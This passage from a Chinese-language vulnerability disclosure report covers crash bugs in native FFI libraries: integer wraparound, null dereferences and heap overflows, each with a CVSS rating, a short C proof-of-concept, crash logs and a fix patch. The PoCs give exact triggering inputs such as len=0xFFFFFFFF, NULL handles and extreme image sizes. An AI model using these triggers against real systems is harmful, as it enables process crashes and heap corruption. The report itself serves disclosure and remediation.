随树 `x86_64_virt` 库以 `libclang_rt.ubsan_minimal` 插桩（NEEDED 可查），`incl %eax` 回绕即跳转到 `__ubsan_handle_add_overflow_minimal_abort`：stderr 打印 `ubsan: add-overflow`，SIGILL 退出（run_exit=132），反汇编确认溢出点正是 L416；无 UBSan 的生产构建则继续执行回绕后的 `CheckWriteCapacity(0)` 与越界读循环（PoC 将 `data` 置于两页 mmap 首可读写页末 4 字节、次页 PROT_NONE，`data[1]` 即落在保护页）。

**前置条件（如实说明）**：正常 CJ 运行时数组长度来自实际 CJ 数组；本条为 FFI 导出边界对 len 取值的整数溢出校验缺失（与 ipc_cj_array_null_validation 同族，但根因是容量预检表达式 uint32 回绕而非 data 判空），需直接调用导出符号并构造 `len=0xFFFFFFFF`。影响限于调用进程，按 Medium 5.5 计。

**上游状态**：v5.1/v6.0/v7.0/master 同文件 L416 均为 `BYTE_SIZE_32 * (value.len + 1)` 且无上限判断，2026-12-16 复核 gitcode master a7ebe7f5 仍无修复；v4.1/v5.0 无 CJ FFI 文件，not_affected。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/ipc_cj_write_array_len_overflow/poc.c） */
int64_t id = FfiRpcMessageSequenceImplCreate();
CJIntArray arr = { (int32_t *)(region + pageSize - 4), 0xFFFFFFFFu };
FfiRpcMessageSequenceImplWriteIntArray(id, arr, &err);  /* ubsan add-overflow SIGILL */
```

完整驱动见 `cases/ipc_cj_write_array_len_overflow/poc.c`；脚本 `tools/harness/repro/ipc_cj_write_array_len_overflow/run.sh`。

**运行结果（2026-12-16，真库 libcj_ipc_ffi.z.so）**：

```
trigger: [run] trigger WriteIntArray(id=1, data=0x... (last 4 bytes of RW page), len=4294967295)
         ubsan: add-overflow
         (SIGILL) trigger_exit=132
         gdb: rip -> libclang_rt.ubsan_minimal.so offset 0x23f8；栈返址 -> libcj_ipc_ffi.z.so offset 0x21b12
         llvm-objdump：CJ_WriteIntArray 0x21a50 incl %eax; 0x21a52 je 0x21b0d; 0x21b0d callq __ubsan_handle_add_overflow_minimal_abort@plt
control: [run] control WriteIntArray(id=1, data=0x..., len=2)
         [run] returned err=0，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/communication/ipc/libcj_ipc_ffi.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/ipc_cj_write_array_len_overflow/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/communication/ipc/interfaces/innerkits/cj` 的 `libcj_ipc_ffi.z.so`（CJ IPC 序列化 FFI）。
- **影响功能**：`FfiRpcMessageSequenceImplWriteByteArray/WriteShortArray/WriteIntArray/WriteBooleanArray/WriteCharArray` 五个写数组入口的容量预检。
- **影响版本**：v5.1（bce8901a）、v6.0（0b8767a2）、v7.0（81236e7b）、master（a7ebe7f5）affected；v4.1/v5.0 无 CJ FFI → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。整数回绕确定的容量检查绕过 + 越界读（真库 UBSan trap SIGILL）。

### 5. 修复建议

把 `value.len + 1` 提升到 `size_t` 计算，使容量预检拒绝巨型 len（补丁 `cases/ipc_cj_write_array_len_overflow/patch.diff`，镜像 `patches/ipc_cj_write_array_len_overflow.patch`）：

```cpp
if (CheckWriteCapacity(BYTE_SIZE_32 * (static_cast<size_t>(value.len) + 1))) {
```

对 Byte/Short/Boolean/CharArray 四处做同样修改；必要时在循环前增加 `value.len` 上限校验。

---

## ability-cj-getwantinfo-null-handle

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/ability/ability_runtime（CJ Ability FFI 库 libcj_ability_ffi.z.so） |
| 源码文件 | frameworks/cj/ffi/cj_want_ffi.cpp |
| 关键行号 | `FFICJWantGetWantInfo` L187-212（L195 cast、L196 `actualWant->GetElement()`）；`FFICJWantGetWantInfoV2` L251-277（L260 同形） |
| CVE 编号 | （新发现；master 9e413b4d 仍无修复） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 两个 Want Getter 未判 `want==nullptr` 即 `actualWant->GetElement()`；传 `WantHandle=NULL` 于 cj_want_ffi.cpp:196 SIGSEGV（真库 run_exit=139）；同文件 Delete/AddEntity/ParseUri 均判空，Getter 漏检 |

```cpp
// cj_want_ffi.cpp（本地修复前形态）
CJWantParams* FFICJWantGetWantInfo(WantHandle want)
{
    CJWantParams* buffer = static_cast<CJWantParams*>(malloc(sizeof(CJWantParams)));
    ...
    auto actualWant = reinterpret_cast<Want*>(want);   // L195
    auto element = actualWant->GetElement();           // L196 want==nullptr -> SEGV
```

### 2. 漏洞详细描述

`FFICJWantGetWantInfo` 分配返回缓冲后直接把 `want` 强转为 `AAFwk::Want*` 并调用 `actualWant->GetElement()`，全程没有 `want == nullptr` 判断；`FFICJWantGetWantInfoV2`（L251-277）在 L260 同形。对比同文件 `FFICJWantDelete`（L178）、`FFICJWantAddEntity`（L234）、`FFICJWantParseUri`（L244）均先判空并返回，说明空句柄是该 FFI 层的预期失败路径，两个 Getter 属漏检。传 `WantHandle=NULL` 即在 L196 解引用空 `Want*`，SIGSEGV 落库内。

**前置条件（如实说明）**：正常 CJ 运行时 WantHandle 来自 `FFICJWantCreateWithWantInfo`，非空；本条为 FFI 导出边界对句柄参数缺少判空的 CWE-476（与 ability_cj_want_null_element、bundle/udmf 空指针族同类），需直接调用导出符号传 NULL。触发无需服务端，纯本地 dlopen 即可。影响限于调用进程，按 Medium 5.5 计。

**上游状态**：v5.0/v5.1/v6.0 仅有 V1（L61/L70 同行无判空），v7.0/master 增加 V2（L251/L260 同缺）；2026-12-16 复核 gitcode master 9e413b4d 仍无修复；v4.1 无 cj_want_ffi.cpp，not_affected。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/ability_cj_getwantinfo_null_handle/poc.c） */
FFICJWantGetWantInfo(NULL);       /* cj_want_ffi.cpp:196 SEGV */
FFICJWantGetWantInfoV2(NULL);     /* L260 同形 */
```

完整驱动见 `cases/ability_cj_getwantinfo_null_handle/poc.c`；脚本 `tools/harness/repro/ability_cj_getwantinfo_null_handle/run.sh`。

**运行结果（2026-12-16，真库 libcj_ability_ffi.z.so）**：

```
trigger: [run] trigger FFICJWantGetWantInfo(nullptr)
         (SIGSEGV) trigger_exit=139
         gdb: pc -> libcj_ability_ffi.z.so file offset 0x2829c
         llvm-addr2line(lib.unstripped)：FFICJWantGetWantInfo.cfi cj_want_ffi.cpp:196
control: [run] control created WantHandle=0x...
         [run] GetWantInfo returned 0x... uri=ohos://demo action=act.demo
         [run] GetWantInfoV2 returned 0x... uri=ohos://demo action=act.demo，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/ability/ability_runtime/libcj_ability_ffi.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/ability_cj_getwantinfo_null_handle/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/ability/ability_runtime` 的 `libcj_ability_ffi.z.so`（CJ Want FFI）。
- **影响功能**：`FFICJWantGetWantInfo` / `FFICJWantGetWantInfoV2`。
- **影响版本**：v5.0（537c7c59）、v5.1（ece6c4ad）、v6.0（67996fa5）仅 V1 受影响；v7.0（af53a61a）、master（9e413b4d）V1+V2 均受影响；v4.1 无文件 → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的空指针解引用（真库 SIGSEGV），影响限于调用进程。

### 5. 修复建议

两入口首行判空 want（补丁 `cases/ability_cj_getwantinfo_null_handle/patch.diff`，镜像 `patches/ability_cj_getwantinfo_null_handle.patch`）：

```cpp
if (want == nullptr) {
    TAG_LOGE(AAFwkTag::DEFAULT, "null want");
    return nullptr;
}
```

---


## image-rgba1010102-budget-wrap

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework（libimage_native.z.so） |
| 源码文件 | frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp |
| 关键行号 | `YUVToRGBA1010102SoftDecode` L586-607（L589 `static_cast<size_t>(yDInfo.yWidth * yDInfo.yHeight * BYTES_PER_PIXEL_RGB)`）；同形 L235 / L479 / L517 |
| CVE 编号 | （新发现；master 08b939bc 已修复） |
| CWE 分类 | CWE-190（整数溢出/回绕）→ CWE-787（堆越界写） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:H/PR:L/UI:N/S:U/C:N/I:L/A:H` = 5.3） |
| 评级依据 | 宽度×高度×3 在 uint32 内回绕为 1，new uint8_t[1] 后 swscale 按 45761×62571 写 RGB24，在 yuv2rgb_write_full 目的写处 SIGSEGV（真库 run_exit=139）；触发需极端几何参数，定 Medium 5.3 |

```cpp
// image_format_convert_utils.cpp（本地修复前形态，YUVToRGBA1010102SoftDecode）
size_t midBufferSize = static_cast<size_t>(yDInfo.yWidth * yDInfo.yHeight * BYTES_PER_PIXEL_RGB); // L589
if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) return false;
uint8_t *midBuffer = new(std::nothrow) uint8_t[midBufferSize]();
...
if (!SoftDecode(srcParam, midParam)) ... // swscale NV12->RGB888 输出到 midBuffer
```

### 2. 漏洞详细描述

`ImageFormatConvertUtils::NV12ToRGBA1010102` / `NV21ToRGBA1010102` 经 `YUVToRGB10` 进入 `YUVToRGBA1010102SoftDecode`，中间缓冲大小在 L589 用 `yDInfo.yWidth * yDInfo.yHeight * 3` 计算：三个操作数均为 uint32，先乘后 `static_cast<size_t>`。取 `w=45761、h=62571` 时 `45761*62571*3 = 8,589,934,593 = 2*2^32+1`，回绕为 1，`new uint8_t[1]` 通过 `==0 || >600MB` 检查；随后 `SoftDecode`（swscale NV12→RGB888）按 45761×62571 输出，在 `libswscale/output.c:1948` `yuv2rgb_write_full` 的 `dest[0] = R >> 22;` 写入 1 字节分配之外的堆内存，SIGSEGV。同文件 L235 `P010ToRGBA10101012SoftDecode`、L479 `RGB10ToYuv`、L517 `RGBA1010102ToP010SoftDecode` 采用同一 uint32 乘法模式（未在本次 PoC 逐一触发）。

**前置条件（如实说明）**：调用方直接调用导出符号并给出极端 `YUVDataInfo` 宽度/高度（正常解码路径需极大图像元数据组合），AC:H；影响为堆破坏/进程崩溃，按 Medium 5.3 计（与 image_framework_p010_budget_wrap 同口径）。

**上游状态**：v5.0/v5.1/v6.0/v7.0 同文件均保留 `(yWidth * yHeight * bpp)` uint32 乘法且无 `CheckMulOverflow`；master 08b939bc 在 L624 增加 `ImageUtils::CheckMulOverflow<uint32_t>(yWidth, yHeight, BYTES_PER_PIXEL_RGB)` 并将乘法改为 `static_cast<size_t>(yWidth) * yHeight * bpp`，全文件 8 处 CheckMulOverflow，已修复（fixed）。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/image_rgba1010102_budget_wrap/poc.c） */
uint8_t *src = mmap(NULL, need, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS|MAP_NORESERVE, -1, 0);
YUVDataInfo yuv = { .yWidth=45761, .yHeight=62571, .uvWidth=22881, .uvHeight=31286,
                    .yStride=45761, .uvStride=45762, .uvOffset=45761u*62571u };
DestConvertInfo dest = { .width=45761, .height=62571, .format=RGBA_1010102, .buffer=dst64 };
NV12ToRGBA1010102(src, yuv, dest, SRGB);  /* midBufferSize=1; swscale 目的写 SIGSEGV */
```

完整驱动见 `cases/image_rgba1010102_budget_wrap/poc.c`；脚本 `tools/harness/repro/image_rgba1010102_budget_wrap/run.sh`。

**运行结果（2026-12-16，真库 libimage_native.z.so）**：

```
trigger: [run] trigger NV12ToRGBA1010102 w=45761 h=62571 ... midBufferSize=(uint32)(w*h*3)=1
         (SIGSEGV) trigger_exit=139
         gdb: pc -> libohosffmpeg.z.so file offset 0x64fc34
         llvm-addr2line：yuv2rgb_write_full third_party/ffmpeg/libswscale/output.c:1948
                        (dest[0] = R >> 22;)，调用帧 yuv2rgb_full_1_c_template output.c:2184
control: [run] control NV12ToRGBA1010102 w=8 h=8 ... midBufferSize=192
         [run] returned true，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/multimedia/image_framework/libimage_native.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/image_rgba1010102_budget_wrap/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/multimedia/image_framework` 的 `libimage_native.z.so`（图像格式转换）。
- **影响功能**：`NV12ToRGBA1010102` / `NV21ToRGBA1010102` 及同文件 L235/L479/L517 三处中间缓冲分配。
- **影响版本**：v5.0 / v5.1 / v6.0 / v7.0 affected；v4.1 无 converter 文件 → not_affected；master 08b939bc 已修复 → fixed。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.3）。整数回绕导致堆越界写（真库 SIGSEGV），触发需极端尺寸元数据。

### 5. 修复建议

四处中间缓冲尺寸先在 64 位/显式溢出检查下计算，再转 `size_t`（与上游 master 修复一致；补丁 `cases/image_rgba1010102_budget_wrap/patch.diff`，镜像 `patches/image_rgba1010102_budget_wrap.patch`）：

```cpp
if (static_cast<uint64_t>(yDInfo.yWidth) * yDInfo.yHeight * BYTES_PER_PIXEL_RGB > PIXEL_MAP_MAX_RAM_SIZE) {
    return false;
}
size_t midBufferSize = static_cast<size_t>(yDInfo.yWidth) * yDInfo.yHeight * BYTES_PER_PIXEL_RGB;
```

---

## image-convert-dest-size-mismatch-p010

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework（libimage_native.z.so） |
| 源码文件 | frameworks/innerkitsimpl/converter/src/image_format_convert.cpp；image_format_convert_utils.cpp |
| 关键行号 | `ConvertImageFormat(ConvertDataInfo,DestConvertInfo)` L354-368；`YUVConvert` L279-317；`YuvP010ToYuv` image_format_convert_utils.cpp:738-748（`DestConvertParam destParam = {yDInfo.yWidth, yDInfo.yHeight}`） |
| CVE 编号 | （新发现；master 08b939bc 仍未修复） |
| CWE 分类 | CWE-787 / CWE-122（堆越界写） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:H/PR:L/UI:N/S:U/C:N/I:L/A:H` = 5.3） |
| 评级依据 | YUVConvert 按 destInfo.width/height=1x1 分配目标缓冲，YuvP010ToYuv 却按源 yuvDataInfo 64x64 写 6144 字节，堆元数据损坏后 sws_freeContext→ff_free_filters→free 崩溃（真库 run_exit=139）；入口未校验目标尺寸一致性，定 Medium 5.3 |

```cpp
// image_format_convert.cpp（本地修复前形态）
uint32_t ImageFormatConvert::ConvertImageFormat(const ConvertDataInfo &srcDataInfo, DestConvertInfo &destInfo)
{
    if (!CheckConvertDataInfo(srcDataInfo)) return ERR_IMAGE_INVALID_PARAMETER;
    if (!IsSupport(destInfo.format)) return ERR_IMAGE_INVALID_PARAMETER;
    if (IsYUVConvert(srcDataInfo.pixelFormat)) return YUVConvert(srcDataInfo, destInfo); // 无 dest 尺寸校验
    return RGBConvert(srcDataInfo, destInfo);
}
// YUVConvert：CreateMemory(destInfo.format, destInfo.allocType, {destInfo.width, destInfo.height}, ...)
// YuvP010ToYuv：DestConvertParam destParam = {yDInfo.yWidth, yDInfo.yHeight};  // 忽略 destInfo 尺寸
```

### 2. 漏洞详细描述

`ImageFormatConvert::ConvertImageFormat(const ConvertDataInfo&, DestConvertInfo&)` 校验源缓冲、源格式与目标格式后，对 YUV 源调用 `YUVConvert`；`YUVConvert` 用调用方提供的 `destInfo.width/height` 通过 `CreateMemory` 分配目标缓冲并把 `destInfo.bufferSize` 设为该尺寸对应大小。对 `YCBCR_P010 → NV12`，转换函数 `NV12P010ToNV12` → `YuvP010ToYuv` 却用 `DestConvertParam destParam = {yDInfo.yWidth, yDInfo.yHeight}`（由源 imageSize/yuvDataInfo 决定）计算目的 stride 与 second slice 偏移，`SoftDecode` 将完整 64×64 P010（6144 字节 NV12）写入仅 1×1（约 2–4 字节）的分配，冲毁堆元数据；随后 `sws_freeContext → ff_free_filters → free` 检测到损坏并 SIGSEGV。`YuvP010ToRGB10`、`RGBToYuvP010` 等以源尺寸构造 destParam 的路径同样存在该不一致。

**前置条件（如实说明）**：需直接调用导出 API 并传入与源尺寸不一致的 `destInfo.width/height`（例如 1×1）；正常 PixelMap 转换路径内部把 dest 尺寸设为源尺寸故不触发。影响为堆越界写/崩溃，按 Medium 5.3 计。

**上游状态**：v5.0/v5.1 的 `ConvertImageFormat(ConvertDataInfo,...)` 走 RGB `cvtFuncMap`（无 `YUVConvert`，无 `YCBCR_P010→NV12` 映射），不受影响；v6.0（bb307c2d）、v7.0（a495bcfa）、master（08b939bc）引入/保留 `YUVConvert` 且无目标尺寸一致性校验，仍未修复。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/image_convert_dest_size_mismatch_p010/poc.c） */
ConvertDataInfo src = { .buffer=srcP010, .bufferSize=12288, .imageSize={64,64},
    .pixelFormat=YCBCR_P010, .yuvDataInfo={ .yWidth=64,.yHeight=64,.uvWidth=32,.uvHeight=32,
    .yStride=64,.uvStride=64,.uvOffset=4096 } };
DestConvertInfo dest = { .width=1, .height=1, .format=NV12 };
ImageFormatConvert::ConvertImageFormat(src, dest);  /* 目标 1x1 分配被 64x64 写入冲毁 */
```

完整驱动见 `cases/image_convert_dest_size_mismatch_p010/poc.c`；脚本 `tools/harness/repro/image_convert_dest_size_mismatch_p010/run.sh`。

**运行结果（2026-12-16，真库 libimage_native.z.so）**：

```
trigger: [run] trigger ConvertImageFormat src=64x64 P010 dest=1x1 NV12
         (SIGSEGV) trigger_exit=139
         gdb: pc -> libc.so offset 0xced5d (get_meta/__libc_free)
         frame #2 libohosffmpeg.z.so offset 0x669e7f = ff_free_filters libswscale/slice.c:393
               caller sws_freeContext libswscale/utils.c:2533
control: [run] control ConvertImageFormat src=64x64 P010 dest=64x64 NV12
         [run] returned 0 dest.bufferSize=6144，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/multimedia/image_framework/libimage_native.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/image_convert_dest_size_mismatch_p010/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/multimedia/image_framework` 的 `libimage_native.z.so`（ImageFormatConvert）。
- **影响功能**：`ConvertImageFormat(ConvertDataInfo, DestConvertInfo)` 的 YUV P010 / RGB→P010 等以源尺寸写目的的转换路径。
- **影响版本**：v6.0 / v7.0 / master affected；v4.1 无 converter；v5.0 / v5.1 该入口无 YUVConvert 且无 P010→NV12 映射 → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.3）。目标尺寸未校验导致堆越界写（真库 SIGSEGV）。

### 5. 修复建议

在 `ConvertImageFormat(ConvertDataInfo, DestConvertInfo)` 入口按源尺寸补齐/校验 `destInfo.width/height`（不一致即返回 `ERR_IMAGE_INVALID_PARAMETER`），或统一让 P010 转换函数按 `destInfo.width/height` 构造 `DestConvertParam`（补丁 `cases/image_convert_dest_size_mismatch_p010/patch.diff`，镜像 `patches/image_convert_dest_size_mismatch_p010.patch`）：

```cpp
if (destInfo.width == 0 || destInfo.height == 0) {
    destInfo.width = static_cast<uint32_t>(srcDataInfo.imageSize.width);
    destInfo.height = static_cast<uint32_t>(srcDataInfo.imageSize.height);
}
if (destInfo.width != static_cast<uint32_t>(srcDataInfo.imageSize.width) ||
    destInfo.height != static_cast<uint32_t>(srcDataInfo.imageSize.height)) {
    return ERR_IMAGE_INVALID_PARAMETER;
}
```

---


## ability-cj-context-null-errptr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/ability/ability_runtime（CJ Ability FFI 库 libcj_ability_ffi.z.so） |
| 源码文件 | frameworks/cj/ffi/cj_application_context_ffi.cpp |
| 关键行号 | `FfiCJApplicationContextSetColorMode` L162-171（L167 `*errCode = ERR_ABILITY_RUNTIME_EXTERNAL_INVALID_PARAMETER;`）；同文件 14 个带 `int32_t *errCode` 的导出入口、16 处写点（L69/81/92/109/120/134/143/155/167/205/210/216/237/248/259/265/276/287 中的对应分支） |
| CVE 编号 | （新发现；master 4ae23f04 仍无修复） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 14 个 ApplicationContext FFI 入口在 `FFIData::GetData` 返回 nullptr 的错误分支直接写 `*errCode`（401），入口不判 errCode 为空；传 id=-1、errCode=NULL 于 L167 写地址 0 SIGSEGV（真库 run_exit=139）；影响限调用进程 |

```cpp
// cj_application_context_ffi.cpp（本地修复前形态，L162-171）
void FfiCJApplicationContextSetColorMode(int64_t id, int32_t colorMode, int32_t *errCode)
{
    auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
    if (context == nullptr) {
        TAG_LOGE(AAFwkTag::CONTEXT, "null context");
        *errCode = ERR_ABILITY_RUNTIME_EXTERNAL_INVALID_PARAMETER;  // L167 未判 errCode 即解引用
        return;
    }
    context->OnSetColorMode(colorMode);
}
```

### 2. 漏洞详细描述

`cj_application_context_ffi.cpp` 中 14 个导出入口（`FfiCJApplicationContextOnOnEnvironment`、`OnOnEnvironmentV2`、`OnOnAbilityLifecycle`、`OnOnApplicationStateChange`、`OnOff`、`SetFont`、`SetLanguage`、`SetColorMode`、`GetRunningProcessInformation`、`KillAllProcesses`、`GetCurrentAppCloneIndex`、`RestartApp`、`ClearUpApplicationData`、`SetSupportedProcessCache`）均以 `int32_t *errCode` 作为调用方提供的输出错误码指针。入口先以 `FFI::FFIData::GetData<CJApplicationContext>(id)` 取句柄，当 id 不存在或已释放（context == nullptr）时，错误分支直接写 `*errCode = ERR_ABILITY_RUNTIME_EXTERNAL_INVALID_PARAMETER;`（401），没有任何 `errCode == nullptr` 检查。传未知句柄 id=-1 且 `errCode=NULL` 即在错误处理路径写地址 0，SIGSEGV 落库内。代表性入口 `FfiCJApplicationContextSetColorMode` 于 L167 触发；同文件 16 处写点（含 RestartApp 的 want==nullptr 分支）均同缺判空。v5.1/v6.0 为 13 个函数/15 处写点，v7.0/master 为 14 个函数/16 处写点。

**前置条件（如实说明）**：正常 CJ 运行时 errCode 指向栈上 int32 变量，id 来自 `FFI::FFIData::Create`；本条为 FFI 导出边界对输出指针缺少判空的 CWE-476（与 color_cj_null_errptr、bundle_cj_zip_null_errptr 同类但组件与入口族不同），需直接调用导出符号并传 errCode=NULL；无需注册任何 context，纯本地 dlopen 即可触发。影响限于调用进程，按 Medium 5.5 计。

**上游状态**：v4.1（84b5ccf4）与 v5.0（537c7c59）无 `cj_application_context_ffi.cpp`（raw 404），not_affected；v5.1（ece6c4ad）、v6.0（67996fa5）、v7.0（af53a61a）、master（4ae23f04）同形且无判空，2026-12-16 复核 master 仍未见修复。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/ability_cj_context_null_errptr/poc.c） */
int32_t err = -12345;
FfiCJApplicationContextSetColorMode(-1, 0, NULL);       /* cj_application_context_ffi.cpp:167 SEGV */
/* control */
FfiCJApplicationContextSetColorMode(-1, 0, &err);       /* returns, err = 401 */
```

完整驱动见 `cases/ability_cj_context_null_errptr/poc.c`；脚本 `tools/harness/repro/ability_cj_context_null_errptr/run.sh`。

**运行结果（2026-12-16，真库 libcj_ability_ffi.z.so）**：

```
trigger: [run] trigger FfiCJApplicationContextSetColorMode(id=-1, colorMode=0, errCode=0)
         (SIGSEGV) trigger_exit=139
         gdb: pc 0x7fffec8664c1 -> libcj_ability_ffi.z.so file offset 0x264c1
         llvm-addr2line(lib.unstripped)：FfiCJApplicationContextSetColorMode.cfi
             cj_application_context_ffi.cpp:167
         反汇编 264c1: movl $401,(%r14)
control: [run] control FfiCJApplicationContextSetColorMode(id=-1, colorMode=0, errCode=0x...)
         [run] returned err=401
         [run] control FfiCJApplicationContextClearUpApplicationData(id=-1, errCode=0x...)
         [run] returned err=401，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/ability/ability_runtime/libcj_ability_ffi.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/ability_cj_context_null_errptr/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/ability/ability_runtime` 的 `libcj_ability_ffi.z.so`（CJ ApplicationContext FFI）。
- **影响功能**：14 个带 `int32_t *errCode` 的 `FfiCJApplicationContext*` 导出入口（错误路径写 *errCode）。
- **影响版本**：v5.1（ece6c4ad）、v6.0（67996fa5）、v7.0（af53a61a）、master（4ae23f04）affected；v4.1/v5.0 无该文件 → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的空指针写（真库 SIGSEGV），影响限于调用进程。

### 5. 修复建议

在 14 个带 `int32_t *errCode` 的入口首行判空 errCode 并立即返回（void 返回、int32_t 返回 -1、`CArrProcessInformation` 返回 `{}`；补丁 `cases/ability_cj_context_null_errptr/patch.diff`，镜像 `patches/ability_cj_context_null_errptr.patch`）：

```cpp
if (errCode == nullptr) {
    TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
    return;  /* 或 -1 / {} */
}
```

---


## image-cj-null-errptr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework（CJ Image FFI 库 libcj_image_ffi.z.so） |
| 源码文件 | frameworks/kits/cj/src/image_ffi.cpp（调用链至 frameworks/innerkitsimpl/codec/src/image_source.cpp） |
| 关键行号 | `FfiOHOSCreateImageSourceByPath` image_ffi.cpp:46-70（L50 `ImageSourceImpl::CreateImageSource(path, *errCode)`、L51 解引用）；崩溃点 image_source.cpp:380 `errorCode = ERR_IMAGE_SOURCE_DATA;`；同文件 20 个带 `uint32_t* errCode/errorCode` 的导出入口、51 处 `*errCode` + 23 处 `*errorCode` |
| CVE 编号 | （新发现；master 08b939bc 仍无修复） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 20 个 ImageSource/ImageCreator/Picture/Metadata CJ FFI 入口未判 errCode 为空即解引用/传引用；传 errCode=NULL 时于 image_source.cpp:380 写地址 0 SIGSEGV（真库 run_exit=139，反汇编 `movl $62980110,(%r15)`）；影响限调用进程 |

```cpp
// image_ffi.cpp（本地修复前形态，L46-52）
FFI_EXPORT int64_t FfiOHOSCreateImageSourceByPath(char* uri, uint32_t* errCode)
{
    IMAGE_LOGD("[ImageSource] FfiOHOSCreateImageSourceByPath start");
    std::string path = FileUrlToRawPath(uri);
    std::unique_ptr<ImageSource> ptr_ = ImageSourceImpl::CreateImageSource(path, *errCode);
    if (*errCode != SUCCESS_CODE) {
        return INIT_FAILED;
    }
    ...
}
// image_source.cpp:378-381
ImageSource::DoImageSourceCreate(..., uint32_t &errorCode, ...)
{
    errorCode = ERR_IMAGE_SOURCE_DATA;   // L380 写空引用
```

### 2. 漏洞详细描述

`image_ffi.cpp` 中 20 个导出的 CJ FFI 入口接收 `uint32_t *errCode`（部分命名 `errorCode`）作为输出错误码指针，但没有任何入口检查 `errCode == nullptr`。代表性入口 `FfiOHOSCreateImageSourceByPath` 把 `*errCode` 作为 `uint32_t&` 传给 `ImageSourceImpl::CreateImageSource`，再进入 `ImageSource::CreateImageSource` → `ImageSource::DoImageSourceCreate(..., uint32_t &errorCode, ...)`；`DoImageSourceCreate` 在 L380 立即写 `errorCode = ERR_IMAGE_SOURCE_DATA;`（0x03C1000E = 62980110）。当调用方传 `errCode=NULL` 时，引用绑定到地址 0，写操作在该函数内触发 SIGSEGV（崩溃 PC 位于 `libimage_native.z.so`，调用来自 `libcj_image_ffi.z.so`）。v5.0/v5.1/v6.0 分支入口向 `CreateImageSource` 传 errCode 指针并在返回后立刻执行 `if (*errCode != SUCCESS_CODE)`，同样在空指针上解引用。其余 19 个入口（ImageSource/ImageCreator/Picture/Metadata 系列）同缺判空。

**前置条件（如实说明）**：正常 CJ 运行时 errCode 指向栈上 uint32 变量；本条为 FFI 导出边界对输出指针缺少判空的 CWE-476（与 color/bundle/ability 的 errCode 族同类，但属于 image_framework CJ 图像 FFI 的另一组入口），需直接调用导出符号并传 errCode=NULL；无需有效图片文件、服务或上下文，纯本地 dlopen 即可触发。影响限于调用进程，按 Medium 5.5 计。

**上游状态**：v4.1（dffe7298）无 `image_ffi.cpp`（raw 404）→ not_affected；v5.0（b7622e00）L60、v5.1（3d19879d）L63、v6.0（bb307c2d）L50、v7.0（a495bcfa）L50、master（08b939bc）L50-51 均为同一无判空形态，2026-12-16 复核 master 仍未见修复。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/image_cj_null_errptr/poc.c） */
int64_t ret = FfiOHOSCreateImageSourceByPath("/nonexistent-img", NULL);
/* control */
uint32_t err = 0; FfiOHOSCreateImageSourceByPath("/nonexistent-img", &err); // id=-1, err=62980110
```

完整驱动见 `cases/image_cj_null_errptr/poc.c`；脚本 `tools/harness/repro/image_cj_null_errptr/run.sh`。

**运行结果（2026-12-16，真库 libcj_image_ffi.z.so）**：

```
trigger: [run] trigger FfiOHOSCreateImageSourceByPath(uri="/nonexistent-img", errCode=0)
         (SIGSEGV) trigger_exit=139
         gdb: pc 0x7fffefb1610c -> libimage_native.z.so file offset 0xd610c
         llvm-addr2line(lib.unstripped)：ImageSource::DoImageSourceCreate
